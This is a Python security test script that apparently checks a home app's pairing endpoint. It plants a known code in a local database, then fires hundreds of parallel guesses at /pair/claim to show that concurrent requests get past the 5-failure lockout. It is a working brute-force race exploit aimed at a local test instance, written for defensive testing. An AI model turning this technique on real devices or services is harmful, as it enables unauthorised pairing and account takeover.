"""Pairing-code brute force: parallel guesses vs the 5-failure lockout, and an
unauthenticated oversized-body DoS on the public /pair/claim endpoint."""

from __future__ import annotations
import concurrent.futures as cf
import random
import sqlite3
import httpx
import sys
from tests.fuzz_api.server import instance


def set_code(i, code):
    db = sqlite3.connect(f"{i.tmp}/homeradar.db")
    for k, v in [
        ("pairing_code", code),
        ("pairing_code_expires_at", "2999-01-01T00:00:00+00:00"),
        ("pairing_fail_count", "0"),
        ("pairing_locked_until", ""),
    ]:
        db.execute(
            "INSERT INTO settings(key,value,updated_at) VALUES(?,?,datetime('now')) ON CONFLICT(key) DO UPDATE SET value=excluded.value",
            (k, v),
        )
    db.commit()
    db.close()


def burst(i, n, workers):
    code = "424242"
    set_code(i, code)
    guesses = [f"{x:06d}" for x in random.sample(range(1_000_000), n) if f"{x:06d}" != code]
    pos = random.randrange(len(guesses))
    guesses.insert(pos, code)
    with httpx.Client(
        base_url=i.base, timeout=30, limits=httpx.Limits(max_connections=workers)
    ) as c:

        def one(g):
            return g, c.post("/pair/claim", json={"code": g}).status_code

        with cf.ThreadPoolExecutor(workers) as ex:
            res = list(ex.map(one, guesses))
    return any(g == code and s == 200 for g, s in res)


def main(trials=15, n=400, workers=64):
    with instance() as i:
        wins = sum(burst(i, n, workers) for _ in range(trials))
        print(
            f"{wins}/{trials} bursts of {n} parallel guesses (64 workers) redeemed the correct code despite 5-failure lockout "
            f"=> ~{wins / trials * n:.0f} effective guesses per lockout window instead of 5"
        )


if __name__ == "__main__":
    main()
